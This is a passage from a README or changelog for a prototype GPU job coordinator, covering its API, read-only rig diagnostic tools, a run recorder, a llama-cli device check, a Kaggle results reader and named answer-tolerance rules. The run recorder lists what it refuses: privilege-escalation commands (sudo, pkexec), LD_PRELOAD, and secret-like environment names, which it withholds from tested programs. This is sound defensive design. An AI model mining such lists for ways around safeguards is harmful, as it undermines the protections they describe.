**Grandchildren and orphans count too (`test-leftovers-v2`, 0.5.145).** The guard walks every process below the test process, at any depth, so a fake llama-cli started by a worker the test started is seen, and named with the program that started it (`program 'sleep' (pid 12, started by 'sh' pid 11)`). If the worker has already ended, Linux would normally hand the still-running llama-cli to process 1 (init), out of sight; `tests/conftest.py` makes the test process a "child subreaper" (`prctl(PR_SET_CHILD_SUBREAPER)`, Linux 3.4+) so such orphans are handed to it instead and caught like any other leftover. The setting is not inherited by the programs tests start, so the worker and coordinator under test behave as they do on a rig. Orphans that finish on their own are collected so they don't stay as zombies; a child that a `subprocess.Popen` or `multiprocessing` object still owns is left for that object (taking it would make `Popen` report exit code 0). Leftovers are stopped deepest first. Without the setting (macOS, old kernels) orphans aren't seen and nothing else changes; a test fails if the setting is missing on Linux, so the orphan checks can't silently skip.

**No code forks the Python process itself (`test-fork-v1`, 0.5.145).** `os.fork()` copies one thread but every thread's locks; if another thread held one (AnyIO's idle threads in tests, uvicorn's in the coordinator), Python code run in the copy can hang forever. Python 3.12+ only warns, and CI runs 3.11, which doesn't. `tests/test_leftovers.py` fails on any `os.fork`, `os.forkpty`, `pty.fork` or multiprocessing "fork" context under `app/`, `tests/` or `demo_worker.py`; start programs with `subprocess` (fork and exec happen in C) and use multiprocessing's "spawn" context.

**Tests that need two programs to overlap wait for it, not for a fixed time (`test-overlap-v1`, 0.5.146).** `test_two_real_exports_at_once_make_one_copy_and_one_plain_refusal` paused export A for a fixed 2 s mid-copy and assumed export B, a fresh Python, would get past its "name already used?" check by then. Under 4 parallel test processes on 2 cores it didn't: A finished first and B gave the other (also correct) refusal, "already exists". A now waits mid-copy until B says it is mid-copy too (at most 60 s). Shown: with B started 2.5 s late, the old test fails 3 of 3 rounds and the new one passes 3 of 3.

## API outline

- `GET /v1/coordinator/key` — public: the coordinator's Ed25519 public key, fingerprint, signed key handovers (`rotations`) and, if set, the announced offline handover key (`handover_key`).
- `python -m app.key_rotation rotate|show|make-handover-key` — CLI only: planned key rotation with a handover signed by both keys, and optionally by the offline handover key (see above).
- `POST /v1/enrollments` — operator only: make a one-time enrollment code for an owner. On a practice ledger it needs `"practice": true`, and that is refused on a real ledger (`practice-guard-v2`).
- `POST /v1/workers/register` — new worker: send the enrollment code, get a key once. Existing worker: send its key to update capabilities.
- `POST /v1/workers/{worker_id}/revoke` — operator only: block a worker's key and requeue its job.
- `POST /v1/jobs` — queue a job (needs `X-Submitter-Token` or `X-Operator-Token`); with `POINTS_TABLE` set, its points come from the table.
- `POST /v1/jobs/next` — worker claims the next queued job it can run (needs its key). Optional `pins=` (`rig-fit-v1`): the sha256 of each model file pinned on the rig, comma-separated, empty for none; the worker always sends it.
- `POST /v1/jobs/{job_id}/submit` — submit a versioned receipt (`bnh-receipt/1`) with the result (needs its key).
- `GET /v1/ledger?limit=&order=&after=` — view simulated accepted-work entries (in pages of `limit`, default 100, at most 1000; `next_after` gets the next page, `ledger-pages-v1`) and points by status. Public view shows each result's bucket and confidence only `PUBLIC_SETTLE_DELAY_SECONDS` after it was accepted (`public-delay-v1`) and never shows result hashes (`public-no-hashes-v1`); its job counts (like `/health`'s) are taken once per `PUBLIC_COUNTS_INTERVAL_SECONDS` window, default 900, and repeated until the next one (`public-counts-v1`, with `jobs_counted_at` and `jobs_next_count_at`), and so are its point totals and consistency check (`totals_taken_at`, since 0.5.63); with `X-Operator-Token` it is live and complete. Every reply names the tolerance rule each task type uses (`agree_rules`); operator rows also name the rule that judged each compared result (`agree_rule`), public rows never do (`live-rule-v1`, since 0.5.115).
- `GET /v1/jobs/{job_id}` — job status and its public audit trail (oldest first, at most 200 events, `events_total` says how many; a refused submission is written once per job, rig and reason, `refusal-log-v1`; each event is `job_id, worker_id, event, detail, at`, without the ledger-wide `id`, `public-events-v1`; a re-check still waiting for its release answers 404 like an unknown job, `recheck-release-v1`).
- `POST /v1/challenges` — operator only: queue a hidden known-answer job; optional `target_worker`, `target_owner` (0.5.94) or `target_tier` aims it at one rig, one person's rigs or a trust tier; refused (`409`) if its input, or a near copy of it (same words ignoring case, spacing, punctuation and settings such as the seed), was a hidden test in a period a ledger copy already covers (`test-reuse-v2`).
- `GET /v1/audits` — operator only: every audit and challenge with its outcome.
- `GET /v1/workers/{worker_id}/trust` — operator only: how a worker's results held up, plus its audit tier (`new`/`established`/`suspect`), the re-check rate that applies to it, `checks_passed` and `strikes`.
- `GET /v1/rewards/report?since=&until=&sign=` — operator only: simulated reward report for a period; `sign=true` adds the coordinator's signature (closed periods only).
- `python -m app.ledger_copy export|info|compare` — CLI only: redacted ledger copy for a closed, settled period, and a check that a newer copy kept an older one's history unchanged (see above).
- `python -m app.publish_report add|check` — CLI only: put a closed period's signed report and ledger copy into `reports/` (the site's /reports/ page and GitHub), and re-check everything already there (see above).
- `GET /health` — public health check: `200` ok or paused / `503` down, `accepting_work`, `paused_since`, uptime, job counts, and the job/receipt schema versions spoken.
- `POST /v1/operator/pause` — operator only: emergency pause (`pause-v1`). Resume only on the server: `python -m app.incident resume --note ...`.
- `GET /v1/operator/health` — operator only: workers, queue, waiting audits, review-queue counts, recent events, consistency problems and warnings.
- `GET /v1/operator/review?needs_person_only=` — operator only: held cases with every answer side by side and whether a person needs to look (read-only). CLI: `python -m app.review`.
- `GET /v1/operator/vouches` — operator only: rigs that agreed with a rig later caught, and confirmations resting only on a caught rig (read-only, no prompts or answers). CLI: `python -m app.vouches`. Since 0.5.44 also `open_aimed_tests` per lead and `leads_to_test`; `python -m app.challenge_pool issue-leads` aims one test at each.

## GPU diagnostic

This probe and the four rig tools below (`hw_inventory`, `gpu_sensors`, `gpu_run`, `phase3_check`) need **nothing installed**: Ubuntu's own `python3`, straight after `git clone` (`bare-python-v1`, see below). The probe, `hw_inventory`, `gpu_sensors` and `phase3_check` also run on Python 3.8 to 3.10 (Ubuntu 20.04/22.04, Debian 11); `gpu_run` needs 3.11 or newer and says so in one line on older ones.

From the prototype directory:

    python3 -m app.gpu_probe_cli

This checks whether `vulkaninfo --summary` can run. Device enumeration is not proof that AI inference works. Since 0.5.77 (`probe-redact-v1`) it runs `vulkaninfo` like the inventory tool below (allow-listed, no shell, a bare environment, so layers from your home folder aren't loaded) and replaces your host name, user name (and the sudo caller's), home-folder names and device UUIDs with `[host]`, `[user]` and `[uuid]` before printing, because people paste this output into the public tester form.

For the full rig inventory (Phase 3 step one), run on the Ubuntu machine with the cards:

    python3 -m app.hw_inventory --out inventory.json

It reads `/etc/os-release`, runs only `uname -r`, `lspci -nnk` and `vulkaninfo --summary` (an allowlist, no shell, no sudo, nothing installed), lists `/dev/dri`, and writes a versioned JSON report (`bnh-hw-inventory/1`; host name, user name, home-folder names and UUIDs redacted) with plain-language findings:

- how many AMD cards `lspci` sees, with PCI IDs, and which kernel driver each uses (warns on `radeon` or none: Vulkan RADV needs `amdgpu`);
- each Vulkan device with its driver and Mesa version (warns when Vulkan only sees a CPU renderer such as llvmpipe, or sees fewer AMD cards than `lspci`);
- `/dev/dri/renderD*` nodes your user can't open (usually the `render` group).

Hostname, username and UUIDs are replaced with `[host]`, `[user]` and `[uuid]`. It refuses to overwrite an existing file and always says `"proves_inference": false`. Missing tools are reported with the Ubuntu package name; installing them, changing drivers or groups is the owner's decision. Tested only against format samples of command output (`tests/test_hw_inventory.py`), not on the real rig yet. Then test each GPU separately.

### GPU sensor readings (temperature, power, VRAM, clocks)

While a test runs on one card, record how hot, busy and full it gets:

    python3 -m app.gpu_sensors                                   # one snapshot of every card
    python3 -m app.gpu_sensors --card card1 --samples 120 --interval 1 --out gpu1-run1-sensors.json

It only **reads** the files the amdgpu driver already publishes under `/sys/class/drm/cardN/device` (`mem_info_vram_*`, `gpu_busy_percent`, `pp_dpm_sclk`/`pp_dpm_mclk`) and its `hwmon` folder (`temp1_*`, `power1_average` or `power1_input`, `power1_cap`, `fan1_input`). No commands, no sudo, never writes to sysfs (no overclocking, fan or power changes), never reads serial numbers or `unique_id`. Connectors (`card0-DP-1`) and render nodes are skipped.

The JSON report (`bnh-gpu-sensors/1`) has each card's PCI slot (to match the inventory), driver, last reading and, over the watch, the lowest/highest/average temperature, power, VRAM use, busy %, core/memory clock and fan speed. Findings warn when a card reaches 85 °C or comes within 5 °C of the driver's own critical limit, when VRAM use reaches 90 %, when a card isn't on `amdgpu`, when a sensor is missing, or when a card stayed at 0 % busy for the whole watch (so the test didn't run there). `--samples` is 1-3600 and `--interval` 0.5-60 s; Ctrl-C keeps the readings taken so far (`stopped_early`). It refuses to overwrite a file, checked before the watch starts, and always says `"proves_inference": false`. Tested only against fake sysfs trees laid out like amdgpu's (`tests/test_gpu_sensors.py`), not on the real rig yet. Throughput and errors still come from the test itself.

### Recording one test run on one card

When you're ready for the first smoke test, run it through the run recorder instead of on its own:

    python3 -m app.gpu_run --card card1 --label "smoke test 1, gpu1" --out gpu1-run1.json \
        --expect-file expected.txt -- ./llama-cli -m models/tiny.gguf -p "Hello" -n 16 --seed 1

It refuses to start if `--out` already exists, if the command is `sudo`/`su`/`doas`/`pkexec`/`runuser`, if an `--env NAME=value` name looks like a secret (`TOKEN`, `SECRET`, `PASS`, `KEY`, `CODE`, ...; every `--env` value is saved in the report), or if `LD_PRELOAD` or `LD_AUDIT` is set (`run-env-v1`, 0.5.168: they load code the report can't hash; `unset` them first). Since 0.5.185 it also refuses when another account on the machine could change the program, a file an argument names, or the GPU driver files, Vulkan layers, loader settings, `.drirc` or shader cache the program would load: the worker's own checks (`record-files-v1`, see below). Since 0.5.186 the Mesa debugging settings only a recording passes (dump, log and trace files, shader replacement folders) are checked too: the folder or file each one names must be safe from other accounts (`record-paths-v1`, see below). Since 0.5.187, settings that make Mesa write in `/tmp` under a fixed or worked-out name (`RADV_DEBUG=pso_history`, `MESA_VK_TRACE`, ...) need the kernel's link protections on when `/tmp` is shared (`record-tmp-v1`, see below). Your shell's secret-looking variables (`OPERATOR_TOKEN`, `BNH_ENROLLMENT_CODE`, `HF_TOKEN`, ...) are held back from the test, and inherited settings that change what runs (`LD_LIBRARY_PATH`, `VK_*`, `GGML_*`, `RADV_*`, `PYTHON*`, ...) are recorded in `command.inherited_settings`. It then hashes the program and every argument that names an existing file (the model, a prompt file), takes one sensor reading of every card, runs your command (no shell, stdin closed, its own process group), reads every card again every `--interval` seconds (0.5-60, default 1) until it ends, stops it and anything it started after `--timeout` seconds (default 900) or on Ctrl-C, and takes one last reading.

The JSON report (`bnh-gpu-run/1`) has the exit code, duration, the sha256 and last 40 lines of stdout and stderr, whether stdout matched what you expected (`--expect-sha256` exact, or `--expect-file` after collapsing whitespace, the same tolerance as `llm:generate`; partial output from a stopped run is never compared), and per card the readings before, the lowest/highest/average during, the readings after and the VRAM the run added. Hostname and username are blanked as in the inventory.

The key finding is **which card actually did the work** (`evidence.target_card_busy`, `evidence.busy_elsewhere`, "busy" meaning at least 10 % `gpu_busy_percent`): if card1 stayed idle while card0 got busy, the report says the test most likely ran on card0 (check the program's device setting, e.g. `GGML_VK_VISIBLE_DEVICES` for llama.cpp's Vulkan build); if no card got busy, it most likely ran on the CPU. It also warns when the card was already busy before the start, on heat, on VRAM at 90 %, and when the run was too short to tell. Exit code 0 means the command succeeded and the output didn't mismatch; 1 means it failed, timed out or mismatched; 2 means it refused to run.

It always says `"proves_inference": false`: one report is a record, and becomes evidence when someone else repeats the same command with the same file hashes and gets the same output. Tested only with small Python programs writing into fake sysfs trees (`tests/test_gpu_run.py`); never run on the real rig yet.

## Phase 3 evidence check (`bnh-phase3-check/1`)

Once the inventory and one `gpu_run` report per card exist, `python3 -m app.phase3_check` reads them (files only, no commands, no GPU needed) and walks the ten Track B items in `docs/ROADMAP.md`:

    python3 -m app.phase3_check --inventory inventory.json gpu0-run1.json gpu1-run1.json --out phase3-check.json

Each item gets `evidenced`, `partial`, `missing` or `problem` with a one-line reason (wrong driver, CPU-only Vulkan, a render node your user can't open, counts that disagree between lspci, Vulkan and `/dev/dri`, cards that aren't PCI device `1002:67df`). A run only counts as a smoke test if it exited cleanly, matched a known-good answer (`--expect-file`/`--expect-sha256`), kept the card it was aimed at busy and no other card, the card is on `amdgpu`, and its PCI slot is one the inventory saw. Cards are matched by PCI slot, not by `cardN`, because names can change after a reboot. "Repeat on GPU 1" needs the same test (same program hash, same argument-file hashes, same expected answer) passing in a second slot; the command line itself may differ, since device flags do. Sensors and versions are never more than `partial`: stability and the runtime's own version (for llama.cpp, the commit) are yours to judge and write down.

The result lists each input by file name and sha256 (never full paths). A run file saying `proves_inference: true` is treated as edited. Exit code 0 = the eight required items are evidenced, 1 = not yet, 2 = a file is missing, not plain JSON, the wrong kind of report, has a field of the wrong type (`rig-report-v1`, see above), or `--out` exists. The files are unsigned, so this catches mistakes and mismatches, not a forger; `proves_inference` stays false. Tested with inventories built from format samples and runs recorded against fake sysfs trees (`tests/test_phase3_check.py`); never run on rig output yet.

## Repeat check for AI answers (0.5.112, `repeat-check-v1`)

Phase 4 asks for "nondeterministic-output tolerance rules". The coordinator already has one: two `llm:generate` answers agree when they're equal after collapsing whitespace. Nobody has measured whether honest RX 470s repeat themselves that closely. If they don't, every honest re-check turns into a "disagreement", tie-breakers pile up and honest rigs get strikes; if the rule is looser than needed, a cheating rig gets room to fake. This tool measures it on the rig, so the rule can be set from evidence:

    # on the rig, once per card, each with its own card setting (as the workers will run)
    LLM_VK_DEVICE=0 python -m app.repeat_check collect --payload job.json --runs 10 --label card0 --out-dir repeat-card0
    LLM_VK_DEVICE=1 python -m app.repeat_check collect --payload job.json --runs 10 --label card1 --out-dir repeat-card1

    # anywhere, files only
    python -m app.repeat_check compare repeat-card0 repeat-card1 --out repeat-check.json

`job.json` is one `llm:generate` payload, written as you'd queue it (`{"model_id": "...", "prompt": "...", "max_tokens": 64, "seed": 0}`). Don't use a hidden test's prompt: the answers are saved as plain files.

- **`collect`** runs the job `--runs` times (1-100) through the worker's own code (`LlmGenerateTask.execute`: the pinned model file is re-hashed, the prompt goes to llama-cli in a private file, the same fixed settings), so each answer is exactly what a worker would send. It writes `run-001.txt`, `run-002.txt`... and `repeat-runs.json` (`bnh-repeat-runs/1`) into a new owner-only folder: each answer's sha256 and time, the job's sha256 (model, prompt, `max_tokens` and seed; never the prompt itself, and `timeout_s` is left out because it doesn't change the answer), the pinned model's sha256, the card settings, and any failed run's reason. It refuses (exit 2) a job the worker would refuse, a machine that can't run `llm:generate`, a bad card setting, and a folder that already exists. Exit 1 if any run failed.
- **`compare`** reads those folders (no GPU needed) and reports (`bnh-repeat-check/1`): per folder, answers, failed runs, and how many different answers byte for byte and under the current rule; every different answer ("variant") with its count, which folders it came from and how it differs from the most common one: `spacing` (the current rule already accepts that), `letter-case` (only capitals differ) or `words` (with the word where it first differs, counted from 1, and how much of the answer came before it); whether each pair of folders' usual answers agree (can card0 re-check card1?); and `current_rule_holds`. The report has hashes, counts and positions, never answer text, so it can be shared. `--show` prints a few words around each first difference on your screen only (terminal codes defused).
- **Refuses (exit 2):** folders for different jobs or made with different model files, two folders with the same label, an answer file that doesn't match its recorded sha256 (edited or swapped), a record that says `proves_inference` isn't `false`, file names other than `run-NNN.txt`, and anything the safe JSON reader refuses (pipes, huge files, keys written twice). Exit 0 = at least two answers, all agreeing under the current rule, no failed runs; 1 = not yet.
- **What it can't tell:** whether the card did the work (that is what `gpu_run` records), or whether an answer is *right*. Agreement on one machine says nothing about another machine's runtime build. `proves_inference` is always false.
- **Tested with a fake llama-cli only** (`tests/test_repeat_check.py`, 54 tests); never run with a real model or on a GPU.

## Did llama-cli really use the GPU? (0.5.213, `llm-device-v1`)

llama.cpp doesn't stop when its GPU backend can't start. If the driver is too old for the CUDA version llama-cli was built with, or its library isn't found, it prints one line (`ggml_cuda_init: failed to initialize CUDA: ...`), registers no GPU, runs the whole model on the CPU and exits 0. The worker throws llama-cli's log away (it can repeat a hidden test's prompt), so an AI job, the repeat check and the Kaggle notebook would all "pass" on the CPU with nothing saying so.

    python -m app.llm_device_check --llama-cli ./llama.cpp/build/bin/llama-cli \
        --model ./models/Qwen2.5-0.5B-Instruct-Q4_K_M.gguf --out device-check.json

- Runs llama-cli **once, exactly as the worker does**: the same short environment (`llm_runner.child_env`), the same flags (`llm_runner.build_command`: `-ngl` from `LLM_GPU_LAYERS`, card from `LLM_VK_DEVICE`, context 2048, temperature 0), with a fixed harmless prompt (`Name one part of a boat.`, 8 tokens). This one time it keeps the log, in a private folder that is deleted afterwards.
- Reads what llama.cpp itself says: `found N CUDA devices` or `failed to initialize CUDA: ...`, `offloaded 25/25 layers to GPU` (printed only when a GPU was registered), and which buffers hold the weights (`CUDA0` / `Vulkan0` are on a card; `CPU_Mapped`, `CUDA_Host`, `Vulkan_Host` are not).
- Verdict: `gpu` (every layer offloaded and weights in a GPU buffer), `partial`, or `cpu`, with a plain reason and at most 24 matching log lines as evidence (never the whole log). Exit 0 = `gpu`; 1 = anything else or llama-cli failed; 2 = refused before running.
- Refuses (exit 2), before anything runs: code other accounts can change (`code-before-rig-v1`), a llama-cli or model file they can change (`run-files-v1`), GPU driver files they can change (`gpu-files-v1`), a bad `LLM_*` setting, a missing file, an `--out` that already exists.
- `hint`: the worker doesn't pass `LD_LIBRARY_PATH` to llama-cli (`llm-run-v1`, unchanged). On some cloud GPU containers the NVIDIA driver library is only found through it; when the verdict isn't `gpu` and `LD_LIBRARY_PATH` is set, the report says so. Running llama-cli by hand with your own shell would hide this, which is why the check uses the worker's environment.
- Since 0.5.216 (`card-lock-v3`) it takes the **card lock** like a worker: `LLM_VK_DEVICE=N` locks card N, unset locks every card, `LLM_GPU_LAYERS=0` locks nothing. If a worker, a repeat check or a `gpu_run` recording is using the card, it stops with exit 2, naming the card and the process, and runs nothing. Stop the worker (or wait for its job) before checking that card. The report's `card_lock` says what was held.
- **What it can't tell:** speed, whether answers are right, or anything about a card it wasn't run on. Tested with a stand-in llama-cli and log lines shaped like the pinned llama.cpp's (`tests/test_llm_device_check.py`, 22 tests, 10 of 10 deliberate breaks caught); never run with a real model or on a GPU.

## Reading a Kaggle results block (0.5.214, `kaggle-results-v1`; v2 0.5.217; v3 0.5.219)

The Kaggle notebook ends with one JSON block to copy and send back. Read by eye it is easy to over-read: a `FAILED` line sits among the `ok` ones, and `llama_bench` can show CUDA speeds even when `device_check` says the worker's own run fell back to the CPU (llama-bench runs with Kaggle's full environment; the worker doesn't).

    python -m app.kaggle_results results.txt          # the copied text, saved to a file
    python -m app.kaggle_results results-summary.json # or the file from Kaggle's Output panel
    python -m app.kaggle_results results.txt --json   # the same verdict as JSON

- Gives each of the notebook's 15 steps `ok`, `failed`, `missing` (the cell didn't run) or `problem` (the line contradicts what it should say: a llama.cpp commit other than the pinned `4762ad7316dc`, a CUDA toolkit newer than the driver tried first, `device_check` saying `cpu` or `partial`, a repeat check that ran anywhere but the GPU, an older notebook version).
- Then four claims, each ticked only from the steps that back it: the test suite passes on Kaggle's Python; llama.cpp (pinned commit) builds with CUDA; the worker's own llama-cli used the GPU (`device_check` = `gpu`); the same AI job repeats on that GPU (repeat check ok **and** tagged `gpu` **and** the device check says `gpu`). A last line, never ticked: anything about the RX 470s, AMD drivers or Vulkan.
- A block with the `copy from here` line but not `copy to here` was cut short while copying and is refused (exit 2) instead of being judged on half its steps. When the device check failed because the code from `main` doesn't have it yet, it says to merge the drafts pull request.
- Read like other files from outside (`json-file-v1`): at most 1 MiB, strict UTF-8, no `NaN`, no key twice, depth 32; every field type-checked (a wrong shape is a `problem`, never a crash, and `false` is not `0`); every value printed through `say`. The code check comes first (`code-before-rig-v1`). Exit 0 = every step ok, 1 = not yet, 2 = can't read it.
- **What it can't tell:** the block is pasted text; this finds failed steps, gaps and contradictions, not an edited block. 53 tests in `tests/test_kaggle_results.py` (two keep its constants and step list equal to the notebook's, so a new notebook step can't go unchecked); 12 of 14 deliberate breaks caught, the other 2 change nothing (a second guard behind the first).
- **v2 (0.5.217, notebook v8):** `driver_cuda` is judged on the toolkit that really built llama-cli (`llama_built_with`), not the first one tried (when the first fails and one newer than the driver builds it, that's a `problem`; a build that doesn't name its toolkit, or names one not in the list, is too); `commit` must look like `git log --oneline` (an error from a failed clone is a `problem`); a model file kept from an earlier Run All and hash-checked again (`already here, hash matched, pinned`) is ok. The notebook side (`kaggle-rerun-v1`, `tests/test_kaggle_notebook.py`): a second Run All in the same Kaggle session no longer reads the previous run's repeat-check report, keeps an old copy of the project code, or fails on the old hardware report; see `kaggle/README.md`.
- **v3 (0.5.219, `paste-repair-v1`): a block damaged on its way back.** The notebook prints plain ASCII (`json.dumps` escapes everything else), so any other character got in while copying. These map back to exactly one ASCII character and are undone, counted, and named at the top of the report: non-breaking and other unusual spaces, invisible characters (zero-width, soft hyphen, byte-order mark), curly double and single quotes, Unicode line breaks, an email reply's `> ` on every line, and a file saved as UTF-16 with its byte-order mark (Windows PowerShell's `>`). Anything else (an em dash for `--`, one-character `...`, French quotes with their added spaces, an accented letter) is refused with its line, column and character name; a value split over two lines (a chat app wrapping long lines) is refused as that. Both point to `results-summary.json` in Kaggle's Output panel, which never goes through a clipboard. Repairs happen before the steps are judged, so they can't change a verdict. 37 tests in `tests/test_kaggle_paste.py`, one of which checks the notebook still prints with `ensure_ascii` on.
- **v4 (0.5.222, notebook v9, `kaggle-timeouts-v1`):** expects notebook v9, whose time limits are real. Every program runs in its own process group, so a step over its limit (or a manual Stop) ends everything it started, not just the shell (on v8 a hung `cmake --build` kept compiling through later cells, and the other side of `pytest | tail` or an orphaned llama-cli kept running); the step reads `FAILED: TimeoutError: stopped after N s, its time limit, with everything it started: ...`. Output that isn't UTF-8 no longer fails a step. `nvidia-smi` and `nvcc` in the build cell get 60 s each (none before; a stuck driver could hold Run All until Kaggle's session limit), and no card is a plain how-to instead of `IndexError`. The internet check and the Hugging Face file list must arrive whole within 30 and 60 s (urllib's timeout only limits each read), the list is read up to 2 MB and type-checked, and its sha256 is used only as exactly 64 lowercase hex characters because it goes into a shell command. 32 tests in `tests/test_kaggle_timeouts.py` run the real cells with stand-ins (real process groups, a dripping answer, a hung nvidia-smi); 27 fail on v8, and the 5 that pass guard what must stay the same.
- **Notebook fix, same v9 and same reader (0.5.296, `kaggle-stop-v1`):** a Stop that lands while `subprocess.Popen` is still starting a command (after the shell started, before `sh()` had its handle) no longer leaves the command running. `sh()` holds Ctrl-C for that instant (a stand-in handler that only records it, put back in a `finally`), then raises `KeyboardInterrupt` inside the `try` that stops the whole process group. Off the main thread, where Python can't swap the handler, `sh()` runs as before. On 0.5.295, 21 of 300 Stops sent at random moments in the first 4 ms left `sleep | cat` running (89 of 300 with the CPUs busy); 0 of 300 now. 4 new tests in `tests/test_kaggle_timeouts.py` put the Stop exactly inside `Popen` (2 fail on 0.5.295; 2 guard that the handler is always given back and that a thread still works); 6 of 6 deliberate breaks caught. The Ctrl-C tests here and in `tests/test_rig_commands.py` now install Python's Ctrl-C handler themselves: a test run started in the background (`pytest ... &` from a script) inherits Ctrl-C ignored, and they used to hang or fail every time that way.
- **Notebook fix, same v9 and same reader (0.5.297, `kaggle-stop-v2`):** two gaps 0.5.296 left. The Ctrl-C handler is now put back inside the `try` that ends the command's group (on 0.5.296 a Stop landing right after it came back, before that `try`, still left the command running), and a held Stop is replayed to the handler that was there with `signal.raise_signal` instead of always raising `KeyboardInterrupt` (so an ignored Ctrl-C stays ignored). 3 tests in `tests/test_kaggle_timeouts.py`; 2 fail on 0.5.296. Stand-in commands only.

```
Fixed copy damage before reading (the notebook prints plain ASCII, so each maps back to one character): 342 non-breaking or other unusual spaces, 114 curly double quotes, 45 email quote marks (>) at line starts

Can't read it: line 12, column 21 of the JSON (counting from the line after 'copy from here') has U+2014 EM DASH; the notebook prints plain ASCII, so it was changed while copying and can't be undone safely. Copy the block again straight from Kaggle, or download results-summary.json from the notebook's Output panel and read that file instead
```

## Tolerance rules have names (0.5.113, `agree-rule-v1`)

The rule that decides whether two answers agree is expected to change once `app.repeat_check` has measured the real cards. Before 0.5.113 nothing recorded which rule judged a dispute, a tie-breaker or a hidden test, and the review queue re-ran *today's* rule over old answers. Shown on 0.5.112: a dispute between `The Salty Hoe` and `the salty hoe` (letter case counts today), then the rule loosened to ignore case: the review queue said "the audit disagreed" while listing both answers as agreeing with each other, with no warning and nothing on record to explain it.

Now:
- **Every rule has a name** in `tasks.AGREE_RULES`: `byte-exact-v1` (`demo:sha256`, and any task that sets none) and `collapse-whitespace-v1` (`llm:generate`: equal after collapsing whitespace). Each task names its rule in `agree_rule`; `results_agree` applies exactly that rule. A name always means the same comparison: `tests/test_agree_rule.py` pins each rule's answer on fixed pairs, so editing a rule in place fails CI. To change the rule, add one with a new name (e.g. `collapse-whitespace-v2`) and point the task at it.
- **The coordinator records the rule** at the end of every comparison's event detail (`[rule=collapse-whitespace-v1]`): `audit_match`, `audit_mismatch`, `passed_challenge`, `failed_challenge`, `tiebreak_majority`, `tiebreak_unresolved`, `tiebreak_held_for_review`. These events are operator-only; ledger copies drop their details except the bare rule name (since 0.5.114). No ledger layout change, no new format number.
- **The review queue says which rule judged each case** (`decided_under`, `current_rule`; one `rule:` line in `python -m app.review`). When they differ, the case is `rule_changed`: its status came from the old rule, `agrees_with` uses today's, and `agreed_with_then` (and "under the old rule: ..." in the text view) re-runs the old rule so both are side by side. A rule this build has never heard of is named, never guessed (`agreed_with_then: null`). Nothing is re-judged automatically: that's a person's call. Operator health counts `review.rule_changed` and warns while it's above 0. A later decision on the same case (a tie-breaker answering) is recorded under the new rule and clears the flag.
- **Cases judged before 0.5.113** have no recorded rule (`decided_under: null`, "not recorded" in the text view) and are not flagged.
- **The repeat check names the rule it measured against** (`current_rule_id` in `bnh-repeat-check/1`), the same name the coordinator records.

What it doesn't do: it doesn't change the rule (that waits for real numbers), doesn't re-judge anything, and didn't put the rule in signed reward reports or ledger copies (0.5.114 does, see the next section). 23 new tests in `tests/test_agree_rule.py` plus 1 in `tests/test_repeat_check.py` (13 fail on the old code with its missing names stubbed in; on the real old code the file can't even import); 16 of 16 deliberate breakages caught.

## Reward reports name the rule (0.5.114, `report-rule-v1`)

Since 0.5.113 the coordinator writes the rule's name next to every comparison, but only in the private audit trail. A published reward report said a result was `confirmed` or `held` without saying under which rule, so after the rule changes (expected once the RX 470s are measured) nobody outside could tell which results were judged under the old one.

Now:
- **Each report entry settled by a comparison names its rule:** `"agree_rule": "collapse-whitespace-v1"` on re-checks, tie-breakers and hidden tests, from the job's latest comparison event. Entries never compared (exact SHA-256 checks, `unverified`, `pending`) have no `agree_rule` key at all, and neither does any entry from a ledger written before 0.5.113, so those reports are byte-identical to before (same `report_sha256`).
- **Ledger copies keep the name and nothing else:** on comparison events the detail becomes exactly `[rule=collapse-whitespace-v1]` (no job ids, no trust tiers, no other text); every other event detail is still dropped. Comparison events of in-period results are kept even when they happened after `until`, because re-checks often settle after a period ends; their timing was already in the copy through the re-check's own result. So a report naming the rule re-checks against its copy (`rewards verify --db copy.sqlite3`).
- **`ledger_copy compare` across the change:** the result has `rule_names_checked`. If the older copy names no rule anywhere (made before 0.5.114), its empty comparison details and the missing `agree_rule` in its report aren't counted as changes, and `rule_names_checked` is `false`. Every other column and number is still compared exactly. Once the older copy names rules, they must match exactly, and a newer copy can't slip any other text into a detail.
- **Privacy:** every held result was reached by a comparison, and every confirmed AI result too, so the name says nothing about which result was a hidden test. The v2 report test now checks entry by entry that v2 adds nothing per result beyond v1.

Compatibility: checking a report signed by 0.5.114 or later needs 0.5.114 or later (older code builds the report without the names and says it differs). A report signed by 0.5.113 from decisions made under 0.5.113 won't re-check any more; that window was one hour and nothing was published. 14 tests in `tests/test_report_rule.py`; 11 of 12 deliberate breakages caught (the 12th was an equivalent change, now the code's simpler form).

## The live ledger names the rules (0.5.115, `live-rule-v1`)

Since 0.5.114 signed reward reports name the rule behind each checked result, but `GET /v1/ledger` said nothing about rules: nobody reading the live ledger could tell which rule is in force today, and the operator had to dig through the private audit trail (`GET /v1/jobs/{id}` with the token) to see which rule judged a row.

Now:
- **Both views name the rules in force:** every reply has `agree_rules`, e.g. `{"demo:sha256": "byte-exact-v1", "llm:generate": "collapse-whitespace-v1"}`, read from the task list on every reply (`tasks.agree_rules_in_force()`), so a build that changes a task's rule changes what the ledger says. Same for everyone; it's the code's own setting.
- **The operator's rows name the rule per result:** with `X-Operator-Token`, each row settled by a comparison has `agree_rule`, from its latest comparison event, the same value the signed report gives (a test checks they match row by row). Rows never compared (exact SHA-256 jobs, `unverified`, re-check still pending) and rows from ledgers written before 0.5.113 have no key at all. Works the same on every page and in both orders (one query per page, not per row).
- **The public rows deliberately don't.** In the public live view a result a re-check disagreed with (`held`) and one that was never checked (`unverified`) look exactly alike: `verifier_method: schema-check`, `confidence: schema-only`. That's on purpose, so a rig can't watch the live ledger to learn which of its results were disputed or were hidden tests. Only the compared one would carry a rule name, so a per-row name would split them apart again (a test replays this). The public reply lists `live-rule-v1` in `public_rules` and `agree_rule` in `hidden_fields`. Per-row rule names stay where they already were: signed reports and ledger copies, which are published per period, after the fact.

14 tests in `tests/test_live_rule.py`, 9 failing on the old code (the other 5 check what must not change); one older test updated (`test_public_hashes.py`: `hidden_fields` now also lists `agree_rule`). 11 of 12 deliberate breakages caught at first; the 12th (counting any later event on the job, not just comparisons) is caught now, after adding a test for it. Software only.

## The public logbook names the rules per period (0.5.116, `reports-rules-v1`)

Signed reports name the rule behind each checked result (0.5.114), but the /reports/ page only showed rig, result and point counts, so a visitor couldn't see which rule judged a period, or that the rule changed between two periods, without downloading the report.

Now `python -m app.publish_report add` writes `agree_rules` into each `reports/index.json` entry and prints it:

    "agree_rules": [{"rule": "collapse-whitespace-v1", "results": 38,
                     "means": "equal after collapsing whitespace"}]

